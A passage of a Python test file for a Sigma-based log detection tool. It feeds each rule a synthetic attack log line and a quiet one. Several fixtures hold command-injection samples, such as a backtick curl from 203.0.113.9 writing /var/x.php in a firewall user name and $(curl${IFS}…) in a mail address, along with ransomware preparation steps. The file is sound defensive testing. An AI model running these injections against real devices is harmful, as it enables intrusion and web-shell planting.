    "Snapshots of Many Virtual Machines Removed": (many(4, lambda i: f"2026-12-20T10:00:{i:02d}Z esx1 shell[288199]: [root]: vim-cmd vmsvc/snapshot.removeall {i}"), ["2026-12-20T10:00:00Z esx1 shell[288199]: [root]: vim-cmd vmsvc/snapshot.removeall 4", "2026-12-20T10:00:09Z esx1 shell[288199]: [root]: vim-cmd vmsvc/getallvms"]),
    "Program Prepared to Encrypt Virtual Machines": (["2026-12-20T10:00:00Z esx1 shell[288199]: [root]: chmod 0777 encrypt.out"], ["2026-12-20T10:00:00Z esx1 shell[288199]: [root]: chmod 0777 backup.sh"]),
    "Many Virtual Machines Switched Off by One User": (many(8, lambda i: f"Dec 20 10:00:{i:02d} pve pvedaemon[3118]: <root@pam> starting task UPID:pve:0000086F:00005452:5BB320AD:qmstop:10{i}:root@pam:"), many(2, lambda i: f"Dec 20 10:00:{i:02d} pve pvedaemon[3118]: <root@pam> starting task UPID:pve:0000086F:00005452:5BB320AD:qmstop:10{i}:root@pam:")
                                                       + many(9, lambda i: f"Dec 20 10:00:{i:02d} pve pvedaemon[3118]: <root@pam> starting task UPID:pve:0000086F:00005452:5BB320AD:vzdump:10{i}:root@pam:")),
    "Backups or Their Storage Deleted": ([veeam(28200, "Backup repository has been deleted")], [veeam(190, "Backup job finished")]),
    "Protection of the Backup Server Switched Off": ([veeam(40201, "Multi-factor authentication has been disabled")], [veeam(40200, "Multi-factor authentication has been enabled")]),
    "Backup Server Refused to Delete Backups": ([veeam(41800, "Failed attempt to delete backup")], [veeam(4180, "x")]),
    "Backup Server Found Malware or Examines Less": ([veeam(41600, "Malware activity detected")], [veeam(110, "Backup job started")]),
    "Command Hidden in the Log Text of a VPN Gateway": (['Dec 20 10:00:00 ns1 0-PPE-0 : default SSLVPN Message 675 0 : "AAAD API: sending login req to aaad for <pitboss PPE unexpectedly died NSPPE;:`id>/var/tmp/x`;# X>, factor 0"'], ["Dec 20 10:00:00 ns1 pitboss[88]: PPE NSPPE-01 (1234) missed too many heartbeats, restarting"]),
    "Unknown Device Registered at the Firewall Manager": (['type=event subtype=dvm pri=information desc="Device,manager,generic,information,log" user="device,..." msg="Unregistered device localhost add succeeded" device="localhost"'], ['type=event subtype=dvm pri=information desc="Device" msg="Device branch7 add succeeded" device="branch7"']),
    "Command in the User Name of a Firewall Sign-in": (['Dec 20 10:00:00 fw1 1,2026/12/20 10:00:00,007,SYSTEM,general,2562,2026/12/20 10:00:00,,general,,0,0,general,informational,"User `curl 203.0.113.9/1.txt -o /var/x.php` logged in via Panorama from Console using http over an SSL connection"'],
                                                       ['Dec 20 10:00:00 fw1 1,2026/12/20 10:00:00,007,SYSTEM,general,2562,2026/12/20 10:00:00,,general,,0,0,general,informational,"User admin logged in via Panorama from Console using http over an SSL connection"']),
    "VPN Gateway Asked for Its Sign-in Service Without a Sign-in": ([log("PulseSecure", f"2026-12-20 10:00:00 - vpn1 - [{BAD}] System()[] - AUT31556: Unauthenticated request url /dana-ws/saml.ws came from IP {BAD}")], [log("PulseSecure", "2026-12-20 10:00:00 - vpn1 - [10.0.0.4] bob(Users)[] - AUT22670: Login succeeded")]),
    "Log Server Removed From a VPN Gateway": ([log("PulseSecure", "vpn1 - [10.0.0.4] admin(Admin Users)[.Administrators] - Syslog server 10.0.0.9 of facility LOCAL0 removed from Events logs"), log("ns1", 'default CMD_EXECUTED 41 0 :  User nsroot - Remote_ip 10.0.0.4 - Command "rm audit syslogAction s1" - Status "Success"')],
                                              [log("ns1", 'default CMD_EXECUTED 41 0 :  User nsroot - Remote_ip 10.0.0.4 - Command "show audit syslogAction" - Status "Success"')]),
    "Firewall Failed the Check of Its Start Program": (["Dec 20 10:00:00 fw1 : Bootloader verification failed at address 0x1000"], ["Dec 20 10:00:00 fw1 : Bootloader verification passed"]),
    "Guest Shell of a Router Used": (["Dec 20 10:00:00 rt1 : %AAA-6-AAA_ACCOUNTING_MESSAGE: update:10.0.7.10@pts/0:admin:guestshell enable (SUCCESS)"], ["Dec 20 10:00:00 rt1 : %AAA-6-AAA_ACCOUNTING_MESSAGE: update:10.0.7.10@pts/0:admin:show version (SUCCESS)"]),
    "Router Offers Its Configuration to Everybody": (["Dec 20 10:00:00 rt1 : %PARSER-5-CFGLOG_LOGGEDCMD: User:admin  logged command:tftp-server nvram:startup-config"], ["Dec 20 10:00:00 rt1 : %PARSER-5-CFGLOG_LOGGEDCMD: User:admin  logged command:tftp-server flash:phone.bin"]),
    "Command in the File Name of a Router Command": (["Dec 20 10:00:00 rt1 : %HA_EM-6-LOG: cli: request platform software package describe file bootflash:$(id).bin"], ["Dec 20 10:00:00 rt1 : %HA_EM-6-LOG: cli: request platform software package describe file bootflash:ios.bin"]),
    "Attack on the VPN Key Exchange of a Firewall": (["Dec 20 10:00:00 fw1 iked[2938]: (203.0.113.1<->203.0.113.2) Received peer certificate chain is longer than 8. Reject this certificate chain"], ["Dec 20 10:00:00 fw1 iked[2938]: (203.0.113.1<->203.0.113.2) Phase 1 completed"]),
    "Logs of the Network Access Server Deleted": (["Dec 20 10:00:00 ise1 CISE_Administrative_and_Operational_Audit 0000019355 1 0 2026-12-20 10:00:00.015 +02:00 0000341162 59101 NOTICE Log-Files: deleted"], ["Dec 20 10:00:00 ise1 CISE_Administrative_and_Operational_Audit 0000019355 1 0 2026-12-20 10:00:00.015 +02:00 0000341162 51000 NOTICE Administrator-Login: ok"]),
    "Command in the Address of a Mail": ([log("postfix/smtpd[7]", f'NOQUEUE: reject: RCPT from x[{BAD}]: 550 5.1.1; from=<a@b.example> to=<"aabb$(curl${{IFS}}203.0.113.9)"@mail.example> proto=ESMTP')], [log("postfix/smtp[7]", "4A1: to=<bob@mail.example>, relay=10.0.0.8[10.0.0.8]:25, status=sent (250 2.0.0 Ok)")]),
})

import test_rule_examples as more  # noqa: E402


class Rules(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.old, S.RULE_DIRS = S.RULE_DIRS, (S.LINUX_BUNDLED,)
        cls.loaded = S.load()
        cls.levels = {r["title"]: r["level"] for r in (*cls.loaded["rules"], *cls.loaded["correlations"])}

    @classmethod
    def tearDownClass(cls):
        S.RULE_DIRS = cls.old

    def found(self, rows):
        out = [{"n": {"ts": f"2026-12-20T10:{i // 60:02d}:{i % 60:02d}"}, "raw": X._flat(r) if isinstance(r, dict) else {"line": i + 1, "text": r}} for i, r in enumerate(rows)]
        X.sigma_pass(out)
        out += X.correlation_pass(out)
        return {re.sub(r"^sigma(?: \(context\))?: ", "", d) for r in out for d in r["n"].get("detected_by") or () if d.startswith("sigma")}

    def test_every_rule_has_examples(self):
        self.assertLessEqual(set(self.loaded["skipped"]), {"below level"}, "only the events that a correlation counts")
        elsewhere = {e["title"] for e in more.EXAMPLES if e["file"].startswith("sigma-linux/")}     # tests/test_rule_examples.py runs these
        self.assertEqual(set(self.levels) - elsewhere, set(RULES))

    def test_each_rule_fires_on_its_act_only(self):
        for title, (hits, quiet) in RULES.items():
            for wrap in (None, gke):
                form = lambda l: [wrap(r, i) if wrap and isinstance(r, str) else r for i, r in enumerate(l)]  # noqa: E731,B023
                with self.subTest(title, wrapped=bool(wrap)):
                    one = [hits] if any(c["title"] == title for c in self.loaded["correlations"]) else [[h] for h in hits]
                    for h in one:
                        self.assertIn(title, self.found(form(h)), h[0])
                    self.assertNotIn(title, self.found(form(quiet)))

    def test_falco_without_its_text(self):
        """falco.yaml: json_include_output_property: false"""
        row = lambda priority: {"hostname": "n2", "time": "2026-12-20T00:31:31.105074854Z", "source": "syscall", "priority": priority, "rule": "Read sensitive file untrusted",  # noqa: E731
                                "output_fields": {"container.id": "c1", "k8s.pod.name": "web-1", "proc.cmdline": "cat /etc/shadow"}}
        self.assertIn("Falco Alert of Error or Warning Level", self.found([row("Warning")]))
        self.assertEqual({"Falco Notice"}, self.found([row("Notice")]))

    def test_the_rules_are_generic_and_say_their_source(self):
        for f in os.listdir(S.LINUX_BUNDLED):
            with open(os.path.join(S.LINUX_BUNDLED, f), encoding="utf-8") as h:
                docs = list(yaml.safe_load_all(h))
            self.assertEqual(len({d["id"] for d in docs}), len(docs))
            for d in docs:
                self.assertTrue("condition adapted" not in d["author"] or d.get("references"), d["title"])


class Noise(unittest.TestCase):
    def test_ordinary_errors_are_context(self):
        """What SigmaHQ's rules for frameworks say to the name of an exception alone (config/sigma_demote.yaml)"""
        with open(S.DEMOTE, encoding="utf-8") as f:
            low = " ".join(str(v) for v in yaml.safe_load(f).values())
        for title in ("Spring Framework Exceptions", "Suspicious SQL Error Messages", "Django Framework Exceptions", "Suspicious SQL Query"):
            self.assertIn(title, low)


class Lines(unittest.TestCase):
    """A program's line, wherever it is, gives the fields that the behaviours and the web rules read"""
    BETWEEN = ("worker 7: heartbeat", uvicorn("GET", "/healthz", 200, "10.0.0.1"))

    def every_wrapper(self, lines, title):
        for name, wrap in WRAPPERS.items():
            with self.subTest(name):
                rows = [wrap(x, i) for i, line in enumerate(lines) for x in (line, *self.BETWEEN)]
                self.assertIn(title, {r["n"].get("rule") for r in read(rows)})

    def test_a_web_scan(self):
        self.every_wrapper(many(80, lambda i: ingress("GET", f"/old/{i}.php", 404, at=i)), "Web scanning")

    def test_guesses_at_a_web_sign_in(self):
        self.every_wrapper(many(30, lambda i: ingress("POST", "/api/login", 401, at=i)), "Web login brute force")
        self.every_wrapper(many(30, lambda i: uvicorn("POST", "/api/login", 401, before=f"2026-12-20 10:00:{i:02d},001 INFO uvicorn.access: ")), "Web login brute force")

    def test_guesses_at_a_sign_in_server(self):
        wrong = {"error": "invalid_user_credentials", "client": "admin-cli"}
        self.every_wrapper(many(20, lambda i: keycloak("LOGIN_ERROR", at=i, **wrong)), "Brute force")
        self.every_wrapper([*many(20, lambda i: keycloak("LOGIN_ERROR", at=i, **wrong)), keycloak("LOGIN", at=25)], "Brute force then success")
        self.every_wrapper(many(20, lambda i: keycloak("LOGIN_ERROR", at=i, user=f"user{i}@example.com", **wrong)), "Password spray")
        self.every_wrapper(many(60, lambda i: keycloak("LOGIN_ERROR", at=i, ip=f"203.0.113.{i % 9}", user=f"user{i}@example.com", **wrong)), "Distributed password spray")

    def test_one_finding_per_address_and_period(self):
        """Seven accounts that one address tried, some twice within the hour"""
        found = lambda lines: [r for r in read([gke(x, i) for i, x in lines]) if (r["raw"] or {}).get("behaviour") == "brute-force"]  # noqa: E731
        tries = [(a * 200 + i, keycloak("LOGIN_ERROR", at=a * 200 + i, user=f"user{a % 7}@example.com", error="invalid_user_credentials")) for a in range(9) for i in range(12)]
        (one,) = found(tries)
        self.assertEqual((one["n"]["src_ip"], len(one["n"]["users"]), one["raw"]["count"], one["n"]["severity"]), (BAD, 7, 108, "medium"))
        (one,) = found([*tries, (1850, keycloak("LOGIN", at=1850, user="user1@example.com"))])
        self.assertEqual((one["n"]["rule"], one["n"]["severity"], one["raw"]["success_for"]), ("Brute force then success", "high", ["user1@example.com"]))
        self.assertIn("then a successful one for user1@example.com", one["n"]["message"])

    def test_the_address_of_a_cdn_is_nobody(self):
        scan = lambda ip, tail="": [gke(ingress("GET", f"/old/{i}.php", 404, ip, at=i).split(" 431 ")[0] + tail, i) for i in range(80)]  # noqa: E731
        found = lambda rows: [(r["n"].get("src_ip"), r["n"]["severity"]) for r in read(rows) if (r["raw"] or {}).get("behaviour") == "web-scan"]  # noqa: E731
        self.assertEqual(found(scan(BAD)), [(BAD, "medium")])
        self.assertEqual(found(scan(CDN)), [])
        self.assertEqual(found(scan(CDN, f' "198.51.100.7, {BAD}, 10.0.0.1"')), [(BAD, "medium")], "the last own address: what is left of it is the visitor's claim")
        self.assertEqual(found(scan("10.0.0.1")), [("10.0.0.1", "medium")], "one browser: one machine inside, no proxy")
        self.assertEqual(found(scan("198.51.100.7", f' "{BAD}"')), [("198.51.100.7", "medium")], "no proxy that we know: its header is a claim")
        rows = [{"@timestamp": f"2026-12-20T10:00:{i % 60:02d}Z", "remote_addr": CDN, "http_x_forwarded_for": BAD, "request": f"GET /old/{i}.php HTTP/1.1", "status": 404, "http_user_agent": "x"} for i in range(80)]
        self.assertEqual(found(rows), [(BAD, "medium")])

    def test_guesses_through_a_cdn_count_for_the_account(self):
        wrong = {"error": "invalid_user_credentials"}
        rows = read([gke(keycloak("LOGIN_ERROR", ip=CDN, at=i, **wrong), i) for i in range(20)])
        self.assertEqual([(r["n"]["user"], r["n"].get("src_ip")) for r in rows if (r["raw"] or {}).get("behaviour")], [("user1@example.com", None)])
        rows = read([gke(keycloak("LOGIN_ERROR", ip=CDN, at=i, user=f"user{i}@example.com", **wrong), i) for i in range(20)])
        self.assertEqual([r for r in rows if (r["raw"] or {}).get("behaviour")], [], "twenty visitors with one typo each")

    def test_the_published_ranges(self):
        self.assertEqual([lib._shared_address(a) for a in (CDN, "::ffff:104.16.0.1", "2606:4700::1", "10.0.0.1", BAD, "8.8.8.8", "web1", "")], ["cdn", "cdn", "cdn", "private", None, None, None, None])

    def test_each_secret_once_for_a_program_and_never_repeated(self):
        lines = ['{"user": "bob", "password": "Tr0ub4dor&3"}', "password_payload={'new': 'abcdefg'}", f"Authorization: Bearer {JWT}", "db is postgres://app:s3cr3tpw@db.example.org/app",
                 '{\\"api_key\\": \\"k-12345678\\"}', "-----BEGIN RSA " + "PRIVATE KEY-----"]    # in two parts: the commit hook looks for the whole
        for line in lines:
            with self.subTest(line):
                got = [r for r in read([gke(line, i) for i in range(3)]) if "Written Into" in str(r["n"].get("rule"))]
                self.assertEqual(len(got), 1)
                self.assertIn("web", got[0]["n"]["message"])
                self.assertFalse(any(x in json.dumps(got) for x in ("Tr0ub4dor", "abcdefg", JWT, "s3cr3tpw", "k-12345678")))

    def test_an_address_in_the_user_name_blames_nobody_else(self):
        """sshd writes the name as it was typed: "a from 198.51.100.7 port 22 ssh2" is a name"""
        said = lambda i: f"Dec 20 10:00:{i:02d} web1 sshd[81]: Failed password for invalid user a from 198.51.100.7 port 22 ssh2 from {BAD} port 4{i:03d} ssh2"  # noqa: E731
        self.assertEqual({r["n"].get("src_ip") for r in read([gke(said(i), i) for i in range(20)]) if (r["raw"] or {}).get("behaviour") == "brute-force"}, {BAD})
        bye = lambda i: f"Dec 20 10:00:{i:02d} web1 sshd[81]: Received disconnect from {BAD} port 4{i:03d}:11: Failed password for root from 198.51.100.7 port 22 ssh2"  # noqa: E731
        self.assertEqual([r["n"]["rule"] for r in read([gke(bye(i), i) for i in range(20)]) if (r["raw"] or {}).get("behaviour")], [], "the visitor's own words")

    def test_guesses_at_ssh(self):
        self.every_wrapper(many(20, lambda i: f"Dec 20 10:00:{i:02d} web1 sshd[81]: Failed password for root from {BAD} port 4{i:03d} ssh2"), "Brute force")

    def test_a_file_of_keycloaks_lines_alone(self):
        rows = read(many(20, lambda i: keycloak("LOGIN_ERROR", at=i, error="invalid_user_credentials")))
        self.assertIn("Brute force", {r["n"].get("rule") for r in rows})
        self.assertEqual({k: rows[0]["n"].get(k) for k in ("ts", "src_ip", "user", "action")},
                         {"ts": "2026-12-20T10:00:00", "src_ip": BAD, "user": "user1@example.com", "action": "sign-in failed"})

    def test_an_ordinary_day_is_quiet(self):
        day = [*many(30, lambda i: keycloak("LOGIN", ip="10.0.0.4", user=f"user{i}@example.com", at=i)), *many(30, lambda i: keycloak("REFRESH_TOKEN_ERROR", ip="10.0.0.4", user="null", at=i, error="invalid_token")),
               *many(90, lambda i: ingress("GET", f"/item/{i}", 200, at=i))]
        self.assertEqual([r["n"]["rule"] for r in read([gke(x, i) for i, x in enumerate(day)]) if r["n"].get("detected_by")], [])

    def test_the_fields_of_each_line(self):
        want = {"src_ip": BAD, "http_method": "GET", "url": "/a?b=1", "http_status": "200"}
        for line in (ingress("GET", "/a?b=1", 200), uvicorn("GET", "/a?b=1", 200), uvicorn("GET", "/a?b=1", 200, before="[2026-12-20 10:00:00 +0000] [7] [INFO] "), uvicorn("GET", "/a?b=1", 200, before="")):
            n = read([gke(line), gke("started")])[0]["n"]
            self.assertEqual({k: n.get(k) for k in want}, want, line)
            self.assertIn((None, "webserver", None), S.profiles(X.sigma_event(X._flat(gke(line)))))
        self.assertEqual(read([gke(ingress("GET", "/", 200, "2001:db8::7")), gke("x")])[0]["n"]["src_ip"], "2001:db8::7")

    def test_the_row_stays_as_it_is(self):
        flat = X._flat(gke(ingress("GET", "/", 200)))
        before = dict(flat)
        X.sigma_event(flat)
        self.assertEqual(flat, before)

    def test_a_table_without_a_reader_of_its_own(self):
        """Who did what, under any column names; a process log is no such table"""
        def rules(**k):
            return {r["n"].get("rule") for r in read([{"timestamp": "2026-12-20T10:00:00Z", **k}])}
        self.assertIn("Administrator Account Made", rules(Actor="ann", Activity="User_Created", TargetUser="svc", **{"New Role": "Global Admin"}))
        self.assertNotIn("Administrator Account Made", rules(Actor="ann", Activity="User_Created", TargetUser="svc", **{"New Role": "Reader"}))
        self.assertNotIn("Administrator Account Made", rules(actor="ann", action="user created", target="svc", role="admin", process="a.exe"))
        rename = [{"time": f"2026-12-20T10:00:{i:02d}Z", "user": "ann", "event": "rename", "file": f"/data/f{i}.docx", "new_name": f"/data/f{i}.docx"} for i in range(40)]
        found = lambda end: "Many Files Got the Same Kind of New Ending" in {r["n"].get("rule") for r in read([{**r, "new_name": r["new_name"] + end} for r in rename])}  # noqa: E731
        self.assertEqual([found(e) for e in (".lck9", ".bak", "")], [True, False, False])

    def test_an_event_of_vcenter_in_each_form(self):
        """A line of its log, the list saved from its page, and the list of PowerCLI say the same"""
        def rules(vm, disk):
            said = f'Reconfigured {vm} on esx1 in Main. Added: (fileName = "ds:///vmfs/volumes/v1/{disk}/{disk}_2.vmdk")'
            line = f"<14>1 2026-12-20T10:00:00Z vc1 vpxd 5531 - - Event [90] [1-1] [2026-12-20T10:00:00Z] [vim.event.VmReconfiguredEvent] [info] [CORP\\ann] [Main] [90] [{said}]"
            page = {"Description": said, "Type": "Information", "Date Time": "2026-12-20T10:00:00Z", "Task": "", "Target": vm, "User": "CORP\\ann"}
            powercli = {"Key": 90, "CreatedTime": "2026-12-20T10:00:00Z", "UserName": "CORP\\ann", "FullFormattedMessage": said}
            return ["Disk of a Domain Controller Attached to Another Virtual Machine" in {r["n"].get("rule") for r in got} for got in (read([line]), read([page]), read([powercli]))]
        self.assertEqual([rules(*v) for v in (("APP7", "CORP-DC01"), ("APP7", "APP7"), ("CORP-DC01", "CORP-DC01"))], [[True] * 3, [False] * 3, [False] * 3])

    def test_a_shell_whose_line_leaves_out_its_name(self):
        row = {"Channel": "Microsoft-Windows-Sysmon/Operational", "EventID": 1, "Computer": "w1", "Image": "C:\\Windows\\System32\\cmd.exe",
               "CommandLine": "/c nltest /dclist:", "ParentImage": "C:\\Users\\ann\\AppData\\Local\\a.exe", "@timestamp": "2026-12-20T10:00:00Z"}
        self.assertIn("Potential Recon Activity Via Nltest.EXE", str([r["n"] for r in read([row])]))


if __name__ == "__main__":
    unittest.main()
